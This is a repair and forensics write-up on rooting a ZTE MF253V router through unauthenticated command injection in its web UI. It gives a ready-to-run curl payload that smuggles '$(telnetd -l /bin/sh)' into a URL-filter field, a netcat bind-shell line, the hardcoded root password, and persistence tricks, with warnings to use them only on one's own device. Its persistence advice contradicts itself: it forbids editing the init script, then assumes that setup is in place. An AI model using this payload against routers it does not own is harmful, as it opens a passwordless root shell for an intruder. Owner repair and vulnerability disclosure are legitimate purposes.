# Root access on the ZTE MF253V (for repair & forensics)

_This documents how we obtained a root shell on **our own** MF253V (firmware
`BD_LRTCMF253VV1.0.0B02`, kernel `3.18.20`, BusyBox `1.23.1`, web server
GoAhead "Webs 2.5") after the band unlock, and what that unlocks for repair.
It exists because the band-unlock story left open questions that only a root
shell could answer (operator provisioning files, clean dumps, live diagnostics)._

> ⚠️ **Read first**
> - Run this **only on a device you own**. It is a command-injection in the
>   device's web UI, documented here as right-to-repair for a discontinued
>   2017 product. Nothing here helps you touch anyone else's router.
> - The resulting `telnetd` **listens on every interface, WAN included**. On
>   this unit LTE WAN never connects (that's the whole point of the project),
>   but if your unit has working LTE: disconnect it while the shell is open,
>   or restrict the port.
> - Everything is reversible. No flashing, no writes to raw MTD, no
>   bootloader contact.

## TL;DR

One unauthenticated HTTP POST turns on a root telnet shell:

```
curl "http://192.168.0.1/goform/goform_set_cmd_process" \
  -H "Referer: http://192.168.0.1/index.html" \
  --data "isTest=false&goformId=URL_FILTER_ADD&addURLFilter=%24%28telnetd%20-l%20%2Fbin%2Fsh%29"
```

then `telnet 192.168.0.1` → root shell (`uid=0`), no password.
(The root password is `zte9x15` anyway — `/etc/rcS-zte` sets it with
`chpasswd` at every boot — but `telnetd -l /bin/sh` skips login entirely.)

## Why it works

The web server registers a hidden `URL_FILTER_ADD` goform (param
`addURLFilter`). The handler forwards the string to the router daemon
(`zte_topsw_router`), which:

1. **splits the value on `;`** — it is treated as a *list* of URLs (so `;`
   cannot be part of a payload), and per entry strips `http://`-style
   prefixes;
2. builds an iptables rule with the entry interpolated **inside double
   quotes**:
   ```
   iptables -t filter -A url_filter -m ztestring --url "%s" -j ACCEPT
   ```
3. passes the whole line to a `system()` wrapper that does **no validation**.

Because the entry sits inside a shell double-quoted context, command
substitution executes: `$( ... )` (and backticks) run before iptables is
even started. `&&telnetd&&`-style payloads (which work on the older 2.6.31
MIPS ZTE dongles) do **not** work here — they stay inside the quotes and
`;` is eaten by the list split. Use `$( )`.

URL-encoding cheat sheet for the POST body:
`$`→`%24` `(`→`%28` `)`→`%29` space→`%20` `/`→`%2F` `:`→`%3A`

## Step by step (verified on our unit)

1. Be on the device's LAN (its Wi-Fi or Ethernet), web UI reachable at
   `http://192.168.0.1/`. **No web login is required** — the endpoint is
   reachable without a session (verified).
2. Optional reachability probe with a harmless URL (adds one real firewall
   rule you can delete later):
   ```
   ...&goformId=URL_FILTER_ADD&addURLFilter=http%3A%2F%2Fexample.org
   → {"result":"success"}
   ```
3. Fire the payload from the TL;DR. Response is `{"result":"success"}`.
4. Check `telnet 192.168.0.1` (port 23). You get:
   ```
   msm LNX.LE.4.0.1-47036-9x35 mdm9607
   / # id
   uid=0(root) gid=0(root)
   / # uname -a
   Linux mdm9607 3.18.20 #1 PREEMPT Wed Mar 15 11:26:41 CST 2017 armv7l
   ```
5. BusyBox on this build also has a capable `nc` (`-l -p -e` all present),
   so a second root service is one line away (see persistence below).

## Making it persist — and the one line that bricked a unit (read this)

> **⚠️ CORRECTION (supersedes earlier advice in this file).** An earlier version of
> this section recommended appending `nc -ll -p 4444 -e /bin/sh` to `/etc/rcS-zte`
> for a second persistent root service, and claimed "a syntax error in rcS-zte does
> not brick … sh continues past a failing line." **That reasoning is wrong and it
> bricked Unit A.** The correction below replaces it.

### Why the `nc` line bricks (mechanism)
`/etc/rcS-zte` is a sequential init script: it brings up networking, the web server,
Wi-Fi and the QCMAP stack **in lines that execute after** the point where the hook
was added. The two persistence commands behave very differently:

- `telnetd -l /bin/sh` **daemonizes** (forks and returns immediately) → the script
  continues. Safe.
- `nc -ll -p 4444 -e /bin/sh` does **not** daemonize. `-ll` is a *keep-listening
  loop*; with no trailing `&` it **blocks in the foreground forever**. `rcS-zte`
  never returns from that line, so **every later init step never runs** — no LAN
  bring-up, no web UI, no Wi-Fi. The device looks dead on all interfaces at every
  boot.

The earlier "sh continues past a failing line" claim is a category error: `sh`
continues past a line that *fails*, but `nc -ll` does not fail — it **succeeds and
never returns**. A hang is not a failed command.

### The rule
- **Do not edit `/etc/rcS-zte` for persistence.** You don't need to: the
  `URL_FILTER_ADD` rule that started telnetd **re-arms `telnetd` at every boot on its
  own** (the router daemon rebuilds the saved URL-filter list). That is the whole
  persistence mechanism — one, well-understood, and reversible by deleting the rule.
- If you ever *must* background a service from an init context, it needs **both** a
  trailing `&` **and** a prior boot-test from a shell you can recover from — never a
  blind append to the live init script.
- Writes are the only thing that ever damaged a unit in this project (this line, and
  diag-port write experiments). Every **read** has been safe.

### Safer alternatives (if you want persistence beyond the URL-filter rule)
`/etc/rcS-zte` contains the vendor's own commented hook (`# telnetd`, near line 132),
and `telnetd` daemonizes, so it is *not* the dangerous case — but editing the live
init script is still unnecessary given the self-re-arming rule. Prefer the vendor
knob instead: `cfg set telnet_debug=1; cfg save` → the vendor's
`wired_mode_switch.sh` restarts telnetd the same way, with no init-script edit.

**SSH, if you want it:** there is no ssh daemon in the firmware, but the
root shadow entry is standard SHA-512 (`$6$…`), so a static **dropbear**
(ARM, soft-float/EABI — this build uses `/lib/ld-linux.so.3`) pushed over
`nc`/`tftp` and started with `-r <key> -p 22` works. We didn't need it
after netcat; noted here so nobody burns time rediscovering the ABI.

### About the injected URL-filter rule

The payload rule that started telnetd is a real firewall rule and — like
the URL-filter list generally — **re-applies at boot** (the router daemon
rebuilds the rules from its saved list). That's *convenient* here (it
re-arms telnetd), but it also means your injected command runs on every
boot until you remove the rule:

- runtime: `iptables -t filter -D url_filter ...` (or list with
  `iptables -t filter -L url_filter -n -v`);
- persistent: delete it in the web UI's firewall/URL-filter page, or find
  the saved list and edit it. There is also a `URL_FILTER_DELETE` goform
  (param `url_filter_delete_id`).
- Our advice: once you have the `rcS-zte` persistence set up, delete the
  injected rules and keep one well-understood mechanism.

## What root actually unlocks (why this matters for repair)

- **Clean, ECC-corrected full dumps.** All 18 MTD partitions are readable:
  `sbl mibib efs2 tz rpm zteflag ztefota nvbak aboot boot scrub modem misc
  recovery fota recoveryfs ztefile system` (the rootfs `system` partition is
  ≈507 MB). A raw dump taken this way has been through the NAND controller's
  ECC — unlike a raw NAND-flash read, UBIFS volumes from it reconstruct
  cleanly (see [`scripts/notes_OOB_ECC.md`](../scripts/notes_OOB_ECC.md) for
  why the ECC-less dump fails). Transfer with `/bin/nc` or `/bin/tftp`
  (both present).
- **The operator's own provisioning files.** The Mezon unit keeps them live
  at `/usr/zte_web/efs_file/nvconfig.ini` — ours reads `;;LTE(38_40).ini`
  with NV 6828 = `0xA000000000` (B38+B40), exactly matching the EFS
  forensics in [`VERIFICATION_RESULTS.md`](VERIFICATION_RESULTS.md). The
  generic stock file instead says `;; LTE(1_3_7_8_20_38)+W(1_8)+GSM`. This
  is the "band provisioning" file the whole band-lock analysis predicted
  but couldn't extract from the ECC-damaged dump.
- **The real operator web UI** lives at `/usr/zte_web/web` (7.9 MB) — with
  it, the goform whitelist and any operator-specific pages become readable.
- **Live diagnostics** for the "won't camp" problem: `dmesg`, `/proc`,
  `cfg show`, QMI/diag state, and on-device QXDM capture via the vendor's
  `zte_debug.sh` mechanism (`/logfs` debug package, default DES3 password
  `20170417`).
- **Writable everything**: `/etc_rw`, `/logfs`, `/cache`, `/usr/zte_web`
  are rw volumes; `/firmware` (modem) is ro — leave it that way.

## Risks & recovery

- **`rcS-zte` edits CAN brick** — not via syntax errors (sh does skip those), but via
  any command that **blocks and never returns** (e.g. a foreground `nc -ll … -e`),
  which stalls all later init steps. Treat `rcS-zte` as off-limits; rely on the
  self-re-arming URL-filter rule instead. Recovery from a blocking-line brick is NOT
  a reboot — the bad line runs again every boot; it needs a write channel to NAND
  (EDL/programmer or chip-off), i.e. the hard path.
- Do **not** write to raw `/dev/mtd*` nodes from here; the ECC/erase-block
  rules still apply. `dd if=` reads are fine.
- Worst case for the injection itself: a malformed iptables rule — cosmetic.
  Reboot clears runtime rules; remove the saved one to stop re-arming.

## Disclosure note

Reported here as owner-repair documentation for a discontinued device
(2017 firmware, operator defunct). We did not notify a vendor; if ZTE
reuses this GoAhead + `zte_topsw_router` stack in **current** products,
treat `URL_FILTER_ADD` as unauthenticated command injection as described
above and patch by validating/escaping the filter entry and requiring a
session for it.